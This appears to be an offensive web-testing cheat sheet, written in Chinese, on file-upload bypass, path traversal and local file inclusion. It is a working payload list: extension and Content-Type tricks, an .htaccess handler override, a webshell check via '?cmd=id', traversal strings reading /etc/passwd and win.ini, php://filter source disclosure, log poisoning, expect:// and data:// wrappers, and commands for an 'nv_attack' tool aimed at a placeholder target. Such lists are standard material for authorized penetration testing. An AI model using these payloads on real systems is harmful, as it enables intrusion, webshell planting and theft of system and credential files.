# 文件上传绕过 / 路径穿越 / LFI

## 1. 上传点定位
- 表单 `<input type="file">`；头像/证件/附件/导入（CSV/XML/图片）/编辑器上传。
- 无表单的接口：fuzz `POST /api/upload`、`/upload`、`/file`、`/attachment` 等路径。

## 2. 上传绕过清单
| 检测点 | 绕过 |
|---|---|
| 前端 accept/JS 校验 | 直接改包，忽略前端校验 |
| 扩展名黑名单 | `shell.php.jpg`、`shell.php%00.jpg`、`shell.pHp`、`shell.php5/.phtml/.pht/.phar`、`shell.jspx`、`shell.asp;.jpg`、`shell.php/.` |
| Content-Type | 改 `image/jpeg`、`image/png`、`application/octet-stream` |
| 图片头校验 | 文件开头加 GIF89a 或 PNG 头（图片马） |
| `.htaccess`（Apache） | 上传 `.htaccess` 内容 `AddType application/x-httpd-php .jpg`，再上传 `shell.jpg` |
| 大小写/双写 | `pHp`、`php` 双写 `pphphp`、尾部空格/点 `shell.php.` |
| Web 服务器解析 | Nginx `PATH_INFO`：`shell.php/a.jpg`；IIS `;` 截断 |
| WAF 内容 | 用短标签 `<?=`，或 `<?php echo \x27x\x27;?>` 分段拼接 |
| 上传目录可执行 | 访问 `/uploads/shell.php?cmd=id` 验证 |

判据：上传返回 200 且响应含文件路径/URL；GET 该路径执行 `id` 返回 `uid=`。

## 3. 路径穿越 / LFI
- payload：
  `../../../../etc/passwd`、`....//....//etc/passwd`、`..%2f..%2f..%2fetc%2fpasswd`、`..%252f..%252fetc%252fpasswd`、`..\\..\\windows\\win.ini`、`/etc/passwd%00`（旧 PHP）
- 编码：`%2e%2e%2f`、UTF-8 重载 `%c0%ae`、`/.` 拼接。
- 读源码：`php://filter/convert.base64-encode/resource=index.php`
- 日志投毒：UA 写入 webshell → `?file=/var/log/nginx/access.log`
- `/proc/self/environ`（需可控 User-Agent）
- 包装器：`data://text/plain;base64,PD9waHAg...`、`expect://id`、`zip://`、`phar://`
- 截断：`.htaccess` 路径截断（旧版本）。

## 4. 判据
- 响应包含 `root:x:0:0:` / `[fonts]` / 源码 base64 字符串；
- 上传成功：返回 URL 且内容类型为脚本执行结果；
- 本项目：`nv_attack tool=upload args=["http://target/upload","--json"]`、`nv_attack tool=fuzz args=["http://target/download?file=1","--param","file","--json"]`。
